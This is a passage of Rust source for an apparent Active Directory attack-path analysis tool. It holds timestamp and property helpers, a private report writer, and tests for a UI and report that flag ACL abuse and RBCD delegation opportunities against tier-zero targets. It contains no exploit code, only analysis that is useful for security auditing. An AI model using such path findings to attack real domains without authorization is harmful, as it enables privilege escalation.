    match blood_time_seconds(graph, id, &["lastlogontimestamp", "lastlogon"]) {
        Some(0) => "LASTLOG: never".to_owned(),
        Some(seconds) if blood_seconds_older_than_days(seconds, 365) => {
            "LASTLOG: > 1 year".to_owned()
        }
        Some(_) => "LASTLOG: < 1 year".to_owned(),
        None => "LASTLOG: unknown".to_owned(),
    }
}

fn blood_time_older_than_days(graph: &Graph, id: NodeId, keys: &[&str], days: u64) -> bool {
    blood_time_seconds(graph, id, keys)
        .is_some_and(|seconds| seconds != 0 && blood_seconds_older_than_days(seconds, days))
}

fn blood_time_seconds(graph: &Graph, id: NodeId, keys: &[&str]) -> Option<u64> {
    let raw = blood_string_prop(graph, id, keys)?;
    parse_blood_time(&raw)
}

fn parse_blood_time(value: &str) -> Option<u64> {
    let trimmed = value.trim();
    if trimmed.is_empty() || trimmed.eq_ignore_ascii_case("never") {
        return Some(0);
    }
    let number = trimmed.parse::<u64>().ok()?;
    if number == 0 {
        return Some(0);
    }
    if number > 116_444_736_000_000_000 {
        return Some((number - 116_444_736_000_000_000) / 10_000_000);
    }
    if number > 10_000_000_000 {
        return Some(number / 1000);
    }
    Some(number)
}

fn blood_seconds_older_than_days(seconds: u64, days: u64) -> bool {
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|duration| duration.as_secs())
        .unwrap_or(0);
    now.saturating_sub(seconds) > days.saturating_mul(86_400)
}

fn blood_bool_prop(graph: &Graph, id: NodeId, keys: &[&str]) -> bool {
    keys.iter()
        .any(|key| graph.node_property_bool_ci(id, key) == Some(true))
}

fn blood_string_prop(graph: &Graph, id: NodeId, keys: &[&str]) -> Option<String> {
    for key in keys {
        if let Some(value) = graph.node_property(id, key) {
            return Some(graph.property_as_string(value));
        }
        if let Some(value) = graph
            .node_props
            .get(id as usize)
            .into_iter()
            .flatten()
            .find_map(|(prop_key, value)| {
                (normalize_prop_key(graph.str(*prop_key)) == normalize_prop_key(key))
                    .then(|| graph.property_as_string(value))
            })
        {
            return Some(value);
        }
    }
    None
}

fn normalize_prop_key(value: &str) -> String {
    value
        .chars()
        .filter(|ch| ch.is_ascii_alphanumeric())
        .flat_map(char::to_lowercase)
        .collect()
}

fn percent(value: usize, total: usize) -> String {
    if total == 0 {
        return "0.0".to_owned();
    }
    let mut text = format!("{:.2}", (value as f64 / total as f64) * 100.0);
    while text.contains('.') && text.ends_with('0') {
        text.pop();
    }
    if text.ends_with('.') {
        text.push('0');
    }
    text
}

fn emit_output(output: Option<PathBuf>, text: &str) -> Result<()> {
    if let Some(path) = output {
        write_private_output(&path, text.as_bytes())?;
    } else {
        println!("{text}");
    }
    Ok(())
}

fn write_private_output(path: &Path, contents: &[u8]) -> Result<()> {
    let mut options = fs::OpenOptions::new();
    options.write(true).create(true).truncate(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.mode(0o600);
    }
    let mut file = options
        .open(path)
        .with_context(|| format!("creating {}", path.display()))?;
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(path, fs::Permissions::from_mode(0o600))
            .with_context(|| format!("restricting permissions on {}", path.display()))?;
    }
    file.write_all(contents)
        .with_context(|| format!("writing {}", path.display()))?;
    file.flush()
        .with_context(|| format!("flushing {}", path.display()))
}

#[cfg(test)]
mod tests {
    use super::*;
    use abh_graph::{GraphBuilder, NodeDraft};
    use abh_schema::EdgeFlags;

    #[test]
    fn right_panel_attribute_metadata_uses_raw_key_and_value() {
        let mut builder = GraphBuilder::new();
        let key = builder.intern("samaccountname").unwrap();
        let value = builder.intern("PEDRO").unwrap();
        let mut draft = NodeDraft::new(NodeKind::User, "PEDRO@CORP.LOCAL");
        draft.props.insert(key, PropertyValue::String(value));
        let id = builder.add_or_get_node(draft).unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.selected = Some(id);
        state.focus = Some(UiFocus::Query);

        let filter =
            ui_query_filter_for_right_line(&graph, &state, "SAM Account Name: PEDRO").unwrap();
        assert_eq!(filter.key, "samaccountname");
        assert_eq!(filter.kind, NodeKind::User);
        assert_eq!(filter.value, QueryLiteral::String("PEDRO".to_owned()));
    }

    #[test]
    fn right_panel_rows_preserve_colliding_raw_property_keys() {
        let mut builder = GraphBuilder::new();
        let first_key = builder.intern("foo_bar").unwrap();
        let second_key = builder.intern("foo-bar").unwrap();
        let first_value = builder.intern("first").unwrap();
        let second_value = builder.intern("second").unwrap();
        let mut draft = NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL");
        draft
            .props
            .insert(first_key, PropertyValue::String(first_value));
        draft
            .props
            .insert(second_key, PropertyValue::String(second_value));
        let id = builder.add_or_get_node(draft).unwrap();
        let graph = builder.finish().unwrap();

        let rows = ui_right_node_detail_rows(&graph, id).unwrap();
        let filters = rows
            .iter()
            .filter_map(|row| match row.action.as_ref() {
                Some(UiClickAction::InsertQueryFilter(filter)) => Some(filter),
                _ => None,
            })
            .map(|filter| (filter.key.clone(), filter.value.clone()))
            .collect::<Vec<_>>();

        assert!(filters.iter().any(|(key, value)| {
            key == "foo_bar" && value == &QueryLiteral::String("first".to_owned())
        }));
        assert!(filters.iter().any(|(key, value)| {
            key == "foo-bar" && value == &QueryLiteral::String("second".to_owned())
        }));
    }

    #[test]
    fn tier_zero_right_panel_filter_inserts_a_working_query() {
        let mut builder = GraphBuilder::new();
        let id = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "USER@CORP.LOCAL"))
            .unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.selected = Some(id);
        state.focus = Some(UiFocus::Query);
        state.query = "nodes(kind=User)".to_owned();
        state.query_cursor = "nodes(kind=User".chars().count();

        let filter = ui_query_filter_for_right_line(&graph, &state, "Tier Zero: false").unwrap();
        assert_eq!(filter.key, "tierzero");
        assert_eq!(filter.value, QueryLiteral::Bool(false));
        let inserted = insert_node_filter(
            &state.query,
            state.query_cursor,
            filter.kind,
            &filter.key,
            filter.value,
        )
        .unwrap();
        assert_eq!(inserted.query, "nodes(kind=User, tierzero=false)");
        let QueryResult::Nodes(nodes) = execute_query(&graph, &inserted.query).unwrap() else {
            panic!("expected node result");
        };
        assert_eq!(nodes, vec![id]);
    }

    #[test]
    fn clicking_right_attribute_inserts_filter_without_running_query() {
        let mut builder = GraphBuilder::new();
        let id = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "PEDRO@CORP.LOCAL"))
            .unwrap();
        let mut graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.selected = Some(id);
        state.query = "nodes(kind=User)".to_owned();
        state.query_cursor = "nodes(kind=User".chars().count();
        state.focus = Some(UiFocus::Query);
        state.hitboxes.push(ui_hitbox(
            1,
            16,
            1,
            1,
            UiClickAction::InsertQueryFilter(UiQueryFilter {
                kind: NodeKind::User,
                key: "name".to_owned(),
                value: QueryLiteral::String("PEDRO@CORP.LOCAL".to_owned()),
            }),
            "Name",
        ));

        handle_ui_click(&mut graph, &PathBuf::new(), &mut state, 2, 1).unwrap();
        assert_eq!(state.query, "nodes(kind=User, name=\"PEDRO@CORP.LOCAL\")");
        assert_eq!(state.focus, Some(UiFocus::Query));
        assert_eq!(state.center_title, "Welcome");
    }

    #[test]
    fn failed_right_attribute_insertion_preserves_query_and_cursor() {
        let mut graph = GraphBuilder::new().finish().unwrap();
        let mut state = UiState::new();
        state.query = "edges(kind=GenericAll)".to_owned();
        state.query_cursor = state.query.chars().count();
        let original_query = state.query.clone();
        let original_cursor = state.query_cursor;
        state.focus = Some(UiFocus::Query);
        state.hitboxes.push(ui_hitbox(
            1,
            10,
            1,
            1,
            UiClickAction::InsertQueryFilter(UiQueryFilter {
                kind: NodeKind::User,
                key: "name".to_owned(),
                value: QueryLiteral::String("PEDRO".to_owned()),
            }),
            "Name",
        ));

        handle_ui_click(&mut graph, &PathBuf::new(), &mut state, 2, 1).unwrap();
        assert_eq!(state.query, original_query);
        assert_eq!(state.query_cursor, original_cursor);
        assert!(state.message.starts_with("filter not inserted:"));
    }

    #[test]
    fn page_keys_parse_and_scroll_center_by_visible_page() {
        assert!(matches!(
            parse_escape_event(b"5~").unwrap(),
            UiEvent::ScrollCenterPage(-1)
        ));
        assert!(matches!(
            parse_escape_event(b"6~").unwrap(),
            UiEvent::ScrollCenterPage(1)
        ));

        let mut graph = GraphBuilder::new().finish().unwrap();
        let mut state = UiState::new();
        state.terminal_width = 80;
        state.terminal_height = 30;
        state.clicked_line.clear();
        state.center_lines = (0..100).map(|row| row.to_string()).collect();
        let page_size = ui_center_page_size(&state);

        handle_ui_event(
            &mut graph,
            &PathBuf::new(),
            &mut state,
            UiEvent::ScrollCenterPage(1),
        )
        .unwrap();
        assert_eq!(state.center_offset, page_size);

        handle_ui_event(
            &mut graph,
            &PathBuf::new(),
            &mut state,
            UiEvent::ScrollCenterPage(-1),
        )
        .unwrap();
        assert_eq!(state.center_offset, 0);
    }

    #[cfg(unix)]
    #[test]
    fn generated_output_permissions_are_owner_only() {
        use std::os::unix::fs::PermissionsExt;

        let path = std::env::temp_dir().join(format!(
            "abh-private-output-test-{}.txt",
            std::process::id()
        ));
        let _ = fs::remove_file(&path);
        write_private_output(&path, b"sensitive report").unwrap();
        assert_eq!(
            fs::metadata(&path).unwrap().permissions().mode() & 0o777,
            0o600
        );
        fs::remove_file(path).unwrap();
    }

    #[test]
    fn sid_only_nodes_render_domain_prefix_in_prebuilt_and_blood_report() {
        let mut builder = GraphBuilder::new();
        let domain_sid = "S-1-5-21-343460641-669348758-2870068117";
        let mut domain = NodeDraft::new(NodeKind::Domain, "WUTAI.VL");
        domain.object_id = Some(domain_sid.to_owned());
        domain.sid = Some(domain_sid.to_owned());
        builder.add_or_get_node(domain).unwrap();

        let source_sid = format!("{domain_sid}-513");
        let mut source = NodeDraft::new(NodeKind::Group, source_sid.as_str());
        source.object_id = Some(source_sid.clone());
        source.sid = Some(source_sid.clone());
        let source = builder.add_or_get_node(source).unwrap();

        let template = builder
            .add_or_get_node(NodeDraft::new(
                NodeKind::CertTemplate,
                "CLIENTAUTH@WUTAI.VL",
            ))
            .unwrap();
        let ca = builder
            .add_or_get_node(NodeDraft::new(
                NodeKind::EnterpriseCA,
                "WUTAI-S022M110-CA@WUTAI.VL",
            ))
            .unwrap();
        let enroll = builder
            .add_edge(
                source,
                template,
                EdgeKind::Enroll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        builder
            .add_edge(
                source,
                ca,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();

        let state = UiState::new();
        let prebuilt = ui_edge_lines(&graph, &state, &[enroll]).remove(0).text;
        let relationships =
            blood_relationship_lines(&graph, Some(NodeKind::Group), None, false).join("\n");
        let rbcd = blood_configure_rbcd_lines(&graph).join("\n");

        assert!(prebuilt.contains(&format!("[Group] (WUTAI.VL) {source_sid}")));
        assert!(relationships.contains(&format!(
            "[+] ACL : (WUTAI.VL) {source_sid}--> Enroll --> CLIENTAUTH@WUTAI.VL"
        )));
        assert!(
            rbcd.is_empty(),
            "certificate authority control must not be reported as RBCD: {rbcd}"
        );
    }

    #[test]
    fn blood_report_filters_default_admin_source_permissions() {
        let mut builder = GraphBuilder::new();
        let mut admins = NodeDraft::new(NodeKind::Group, "DOMAIN ADMINS@CORP.LOCAL");
        admins.object_id = Some("S-1-5-21-1-512".to_owned());
        admins.sid = Some("S-1-5-21-1-512".to_owned());
        let admins = builder.add_or_get_node(admins).unwrap();
        let helpdesk = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "HELPDESK@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "WS01.CORP.LOCAL"))
            .unwrap();
        builder
            .add_edge(
                admins,
                target,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        builder
            .add_edge(
                helpdesk,
                target,
                EdgeKind::GenericWrite,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();

        let rbcd = blood_configure_rbcd_lines(&graph).join("\n");
        let relationships =
            blood_relationship_lines(&graph, Some(NodeKind::Group), None, false).join("\n");
        assert!(!rbcd.contains("DOMAIN ADMINS"));
        assert!(!relationships.contains("DOMAIN ADMINS"));
        assert!(rbcd.contains("HELPDESK"));
        assert!(relationships.contains("HELPDESK"));
    }

    #[test]
    fn blood_rbcd_configuration_requires_computer_targets_and_classifies_access() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let computer = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "WS01.CORP.LOCAL"))
            .unwrap();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "BOB@CORP.LOCAL"))
            .unwrap();
        let group = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "HELPDESK@CORP.LOCAL"))
            .unwrap();

        for kind in [
            EdgeKind::AddAllowedToAct,
            EdgeKind::GenericWrite,
            EdgeKind::WriteDacl,
            EdgeKind::AllExtendedRights,
        ] {
            builder
                .add_edge(
                    source,
                    computer,
                    kind,
                    EdgeFlags::default(),
                    BTreeMap::new(),
                )
                .unwrap();
        }
        for (target, kind) in [
            (user, EdgeKind::GenericWrite),
            (group, EdgeKind::GenericAll),
        ] {
            builder
                .add_edge(source, target, kind, EdgeFlags::default(), BTreeMap::new())
                .unwrap();
        }
        let graph = builder.finish().unwrap();
        let rbcd = blood_configure_rbcd_lines(&graph);

        assert_eq!(rbcd.len(), 3, "{rbcd:#?}");
        assert!(rbcd
            .iter()
            .any(|line| line.contains("RBCD (direct attribute write)")));
        assert!(rbcd
            .iter()
            .any(|line| line.contains("RBCD (broad computer control)")));
        assert!(rbcd
            .iter()
            .any(|line| line.contains("RBCD (indirect ACL takeover)")));
        assert!(rbcd.iter().all(|line| line.contains("WS01.CORP.LOCAL")));
        assert!(rbcd.iter().all(|line| !line.contains("AllExtendedRights")));
        assert!(rbcd.iter().all(|line| !line.contains("BOB@CORP.LOCAL")));
        assert!(rbcd.iter().all(|line| !line.contains("HELPDESK")));
    }

    #[test]
    fn blood_rbcd_capability_maps_only_supported_edge_kinds() {
        for kind in [
            EdgeKind::AddAllowedToAct,
            EdgeKind::WriteAccountRestrictions,
        ] {
            assert_eq!(
                BloodRbcdCapability::from_edge_kind(kind),
                Some(BloodRbcdCapability::DirectAttributeWrite)
            );
        }
        for kind in [EdgeKind::GenericAll, EdgeKind::GenericWrite] {
            assert_eq!(
                BloodRbcdCapability::from_edge_kind(kind),
                Some(BloodRbcdCapability::BroadComputerControl)
            );
        }
        for kind in [
            EdgeKind::Owns,
            EdgeKind::WriteDacl,
            EdgeKind::WriteOwner,
            EdgeKind::WriteOwnerRaw,
        ] {
            assert_eq!(
                BloodRbcdCapability::from_edge_kind(kind),
                Some(BloodRbcdCapability::IndirectAclTakeover)
            );
        }
        assert_eq!(
            BloodRbcdCapability::from_edge_kind(EdgeKind::AllExtendedRights),
            None
        );
    }

    #[test]
    fn blood_user_relationships_keep_only_remote_management_memberof_and_psremote() {
        let mut builder = GraphBuilder::new();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let helpdesk = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "HELPDESK@CORP.LOCAL"))
            .unwrap();
        let remote_management = builder
            .add_or_get_node(NodeDraft::new(
                NodeKind::Group,
                "REMOTE MANAGEMENT USERS@CORP.LOCAL",
            ))
            .unwrap();
        let computer = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "WS01.CORP.LOCAL"))
            .unwrap();
        for (dst, kind) in [
            (helpdesk, EdgeKind::MemberOf),
            (remote_management, EdgeKind::MemberOf),
            (computer, EdgeKind::CanPSRemote),
        ] {
            builder
                .add_edge(user, dst, kind, EdgeFlags::default(), BTreeMap::new())
                .unwrap();
        }
        let graph = builder.finish().unwrap();

        let relationships =
            blood_relationship_lines(&graph, Some(NodeKind::User), None, true).join("\n");
        assert!(!relationships.contains("HELPDESK"));
        assert!(relationships.contains("REMOTE MANAGEMENT USERS"));
        assert!(relationships.contains("CanPSRemote"));
    }

    #[test]
    fn hidden_relationship_summary_uses_singular_and_plural_grammar() {
        assert_eq!(
            hidden_relationships_line(1),
            "... 1 similar relationship was hidden ..."
        );
        assert_eq!(
            hidden_relationships_line(3),
            "... 3 similar relationships were hidden ..."
        );
    }

    #[test]
    fn prebuilt_edge_rows_compress_repeated_source_relationships_by_target_priority() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let other = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "ZZZ GROUP@CORP.LOCAL"))
            .unwrap();
        let second_other = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "AAA GROUP@CORP.LOCAL"))
            .unwrap();
        let computer = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "WS01.CORP.LOCAL"))
            .unwrap();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "TARGET.USER@CORP.LOCAL"))
            .unwrap();
        let domain = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Domain, "CORP.LOCAL"))
            .unwrap();
        let mut high_value = NodeDraft::new(NodeKind::Group, "TIER0 GROUP@CORP.LOCAL");
        high_value.flags.set(NodeFlags::HIGH_VALUE, true);
        let high_value = builder.add_or_get_node(high_value).unwrap();

        let edge_other = builder
            .add_edge(
                source,
                other,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let edge_computer = builder
            .add_edge(
                source,
                computer,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let edge_second_other = builder
            .add_edge(
                source,
                second_other,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let edge_user = builder
            .add_edge(
                source,
                user,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let edge_domain = builder
            .add_edge(
                source,
                domain,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let edge_high_value = builder
            .add_edge(
                source,
                high_value,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let state = UiState::new();

        let rows = ui_edge_lines(
            &graph,
            &state,
            &[
                edge_other,
                edge_second_other,
                edge_computer,
                edge_user,
                edge_domain,
                edge_high_value,
            ],
        );
        let text = rows.iter().map(|row| row.text.as_str()).collect::<Vec<_>>();

        assert_eq!(rows.len(), 4);
        assert!(text[0].contains("[Domain] CORP.LOCAL"));
        assert!(text[1].contains("[Group] TIER0 GROUP@CORP.LOCAL"));
        assert!(text[2].contains("[User] TARGET.USER@CORP.LOCAL"));
        assert_eq!(text[3], "... 3 similar relationships were hidden ...");
        let clickable_edges = rows
            .iter()
            .flat_map(|row| row.spans.iter())
            .filter_map(|span| match &span.action {
                UiClickAction::SelectEdge(id) => Some(*id),
                _ => None,
            })
            .collect::<BTreeSet<_>>();
        assert!(clickable_edges.contains(&edge_high_value));
        assert!(clickable_edges.contains(&edge_domain));
        assert!(clickable_edges.contains(&edge_user));

        let mut state = UiState::new();
        ui_set_center_edges(
            &graph,
            &mut state,
            "Compressed edges",
            &[
                edge_other,
                edge_second_other,
                edge_computer,
                edge_user,
                edge_domain,
                edge_high_value,
            ],
        )
        .unwrap();
        assert_eq!(state.center_lines.len(), 4);
        assert_eq!(state.center_stats.rows, 6);
        assert_eq!(state.center_stats.edges, 6);
        let UiClickAction::ExpandHiddenRows { row, rows } =
            state.center_clicks.get(&3).cloned().expect("summary click")
        else {
            panic!("summary row should expand hidden rows");
        };
        assert_eq!(row, 3);
        assert_eq!(rows.len(), 3);
        ui_expand_hidden_rows(&mut state, row, rows);
        assert_eq!(state.center_lines.len(), 6);
        assert!(!state
            .center_lines
            .iter()
            .any(|line| { line == "... 3 similar relationships were hidden ..." }));
        let expanded_edges = state
            .center_spans
            .iter()
            .filter(|(idx, _)| **idx >= 3)
            .flat_map(|(_, spans)| spans.iter())
            .filter_map(|span| match &span.action {
                UiClickAction::SelectEdge(id) => Some(*id),
                _ => None,
            })
            .collect::<BTreeSet<_>>();
        assert!(expanded_edges.contains(&edge_computer));
        assert!(expanded_edges.contains(&edge_other));
        assert!(expanded_edges.contains(&edge_second_other));
    }

    #[test]
    fn edge_rows_keep_fewer_than_six_similar_relationships_uncompressed() {
        for relationship_count in 1..=5 {
            let mut builder = GraphBuilder::new();
            let source = builder
                .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
                .unwrap();
            let ids = (1..=relationship_count)
                .map(|idx| {
                    let target = builder
                        .add_or_get_node(NodeDraft::new(
                            NodeKind::Computer,
                            format!("WS{idx:02}.CORP.LOCAL"),
                        ))
                        .unwrap();
                    builder
                        .add_edge(
                            source,
                            target,
                            EdgeKind::GenericAll,
                            EdgeFlags::default(),
                            BTreeMap::new(),
                        )
                        .unwrap()
                })
                .collect::<Vec<_>>();
            let graph = builder.finish().unwrap();

            let rows = ui_edge_lines(&graph, &UiState::new(), &ids);

            assert_eq!(rows.len(), relationship_count);
            assert!(!rows
                .iter()
                .any(|row| row.text.contains("similar relationships were hidden")));
        }
    }

    #[test]
    fn blood_edge_lines_compress_repeated_relationships_and_keep_small_groups() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let targets = (1..=6)
            .map(|idx| {
                builder
                    .add_or_get_node(NodeDraft::new(
                        NodeKind::Computer,
                        format!("WS{idx:02}.CORP.LOCAL"),
                    ))
                    .unwrap()
            })
            .collect::<Vec<_>>();
        for target in &targets {
            builder
                .add_edge(
                    source,
                    *target,
                    EdgeKind::GenericAll,
                    EdgeFlags::default(),
                    BTreeMap::new(),
                )
                .unwrap();
        }
        for target in targets.iter().take(5) {
            builder
                .add_edge(
                    source,
                    *target,
                    EdgeKind::WriteDacl,
                    EdgeFlags::default(),
                    BTreeMap::new(),
                )
                .unwrap();
        }
        let graph = builder.finish().unwrap();

        let lines = blood_edge_lines(
            &graph,
            "TEST",
            &[EdgeKind::GenericAll],
            Some(NodeKind::User),
        );

        assert_eq!(lines.len(), 4);
        assert!(lines[0].contains("WS01.CORP.LOCAL"));
        assert!(lines[1].contains("WS02.CORP.LOCAL"));
        assert!(lines[2].contains("WS03.CORP.LOCAL"));
        assert_eq!(lines[3], "... 3 similar relationships were hidden ...");

        let small = blood_edge_lines(&graph, "TEST", &[EdgeKind::WriteDacl], Some(NodeKind::User));
        assert_eq!(small.len(), 5);
        assert!(!small
            .iter()
            .any(|line| line.contains("similar relationships")));
    }

    #[test]
    fn verbose_blood_report_keeps_repeated_relationship_rows_uncompressed() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        for idx in 1..=6 {
            let target = builder
                .add_or_get_node(NodeDraft::new(
                    NodeKind::Computer,
                    format!("WS{idx:02}.CORP.LOCAL"),
                ))
                .unwrap();
            builder
                .add_edge(
                    source,
                    target,
                    EdgeKind::GenericAll,
                    EdgeFlags::default(),
                    BTreeMap::new(),
                )
                .unwrap();
        }
        let graph = builder.finish().unwrap();

        let compressed = blood_report(&graph).unwrap();
        assert!(compressed.contains("... 3 similar relationships were hidden ..."));

        let full = blood_report_uncompressed(&graph).unwrap();
        assert!(!full.contains("similar relationships were hidden"));
        for idx in 1..=6 {
            assert!(full.contains(&format!("WS{idx:02}.CORP.LOCAL")));
        }
    }

    #[test]
    fn compressed_edge_summary_expands_only_clicked_group() {
        let mut builder = GraphBuilder::new();
        let source_a = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let source_b = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "BOB@CORP.LOCAL"))
            .unwrap();
        let mut ids = Vec::new();
        for source in [source_a, source_b] {
            for idx in 1..=6 {
                let target = builder
                    .add_or_get_node(NodeDraft::new(
                        NodeKind::Computer,
                        format!("WS{idx:02}-{source}.CORP.LOCAL"),
                    ))
                    .unwrap();
                ids.push(
                    builder
                        .add_edge(
                            source,
                            target,
                            EdgeKind::GenericAll,
                            EdgeFlags::default(),
                            BTreeMap::new(),
                        )
                        .unwrap(),
                );
            }
        }
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();

        ui_set_center_edges(&graph, &mut state, "Two compressed groups", &ids).unwrap();
        assert_eq!(
            state
                .center_lines
                .iter()
                .filter(|line| line.as_str() == "... 3 similar relationships were hidden ...")
                .count(),
            2
        );
        let UiClickAction::ExpandHiddenRows { row, rows } = state
            .center_clicks
            .get(&3)
            .cloned()
            .expect("first summary click")
        else {
            panic!("first summary row should expand");
        };
        ui_expand_hidden_rows(&mut state, row, rows);

        assert_eq!(
            state
                .center_lines
                .iter()
                .filter(|line| line.as_str() == "... 3 similar relationships were hidden ...")
                .count(),
            1
        );
        let UiClickAction::ExpandHiddenRows { row, rows } = state
            .center_clicks
            .get(&9)
            .cloned()
            .expect("shifted second summary click")
        else {
            panic!("second summary row should remain expandable");
        };
        assert_eq!(row, 9);
        assert_eq!(rows.len(), 3);
    }

    #[test]
    fn generated_blood_report_summary_expands_hidden_rows() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        for idx in 1..=6 {
            let target = builder
                .add_or_get_node(NodeDraft::new(
                    NodeKind::Computer,
                    format!("WS{idx:02}.CORP.LOCAL"),
                ))
                .unwrap();
            builder
                .add_edge(
                    source,
                    target,
                    EdgeKind::GenericAll,
                    EdgeFlags::default(),
                    BTreeMap::new(),
                )
                .unwrap();
        }
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();

        ui_set_generated_blood_report(&graph, &mut state).unwrap();
        let summary_row = state
            .center_lines
            .iter()
            .position(|line| line == "... 3 similar relationships were hidden ...")
            .expect("compressed Blood report summary");
        let UiClickAction::ExpandHiddenRows { row, rows } = state
            .center_clicks
            .get(&summary_row)
            .cloned()
            .expect("Blood summary click")
        else {
            panic!("Blood summary row should expand hidden rows");
        };
        assert_eq!(row, summary_row);
        assert_eq!(rows.len(), 3);
        ui_expand_hidden_rows(&mut state, row, rows);

        assert!(state.center_lines[row].contains("WS04.CORP.LOCAL"));
        assert!(state.center_lines[row + 1].contains("WS05.CORP.LOCAL"));
        assert!(state.center_lines[row + 2].contains("WS06.CORP.LOCAL"));
        assert!(state.center_spans.get(&row).is_some_and(|spans| {
            spans
                .iter()
                .any(|span| matches!(&span.action, UiClickAction::SelectEdge(_)))
        }));
    }

    #[test]
    fn repeated_relationship_target_tiebreak_prefers_domain_user_computer_other() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let group = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "TEAM@CORP.LOCAL"))
            .unwrap();
        let computer = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "WS01.CORP.LOCAL"))
            .unwrap();
        let second_computer = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "WS02.CORP.LOCAL"))
            .unwrap();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "BOB@CORP.LOCAL"))
            .unwrap();
        let domain = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Domain, "CORP.LOCAL"))
            .unwrap();
        let second_group = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "OTHER@CORP.LOCAL"))
            .unwrap();
        let ids = [group, second_group, computer, second_computer, user, domain]
            .into_iter()
            .map(|target| {
                builder
                    .add_edge(
                        source,
                        target,
                        EdgeKind::GenericAll,
                        EdgeFlags::default(),
                        BTreeMap::new(),
                    )
                    .unwrap()
            })
            .collect::<Vec<_>>();
        let graph = builder.finish().unwrap();
        let state = UiState::new();

        let rows = ui_edge_lines(&graph, &state, &ids);
        let text = rows.iter().map(|row| row.text.as_str()).collect::<Vec<_>>();

        assert_eq!(rows.len(), 4);
        assert!(text[0].contains("[Domain] CORP.LOCAL"));
        assert!(text[1].contains("[User] BOB@CORP.LOCAL"));
        assert!(text[2].contains("[Computer] WS01.CORP.LOCAL"));
        assert_eq!(text[3], "... 3 similar relationships were hidden ...");
    }

    #[test]
    fn ui_high_value_targets_include_tier_zero_defaults() {
        let mut builder = GraphBuilder::new();
        let admins = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "DOMAIN ADMINS@CORP.LOCAL"))
            .unwrap();
        let graph = builder.finish().unwrap();

        assert_eq!(graph.bitmap("high_value").len(), 0);
        assert!(graph.bitmap("tier_zero").contains(admins));
        assert_eq!(ui_high_value_target_nodes(&graph), vec![admins]);
    }

    #[test]
    fn tier_zero_paths_stop_at_highest_reachable_priority_per_source() {
        let mut builder = GraphBuilder::new();
        let domain = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Domain, "CORP.LOCAL"))
            .unwrap();
        let mut dc = NodeDraft::new(NodeKind::Computer, "DC01.CORP.LOCAL");
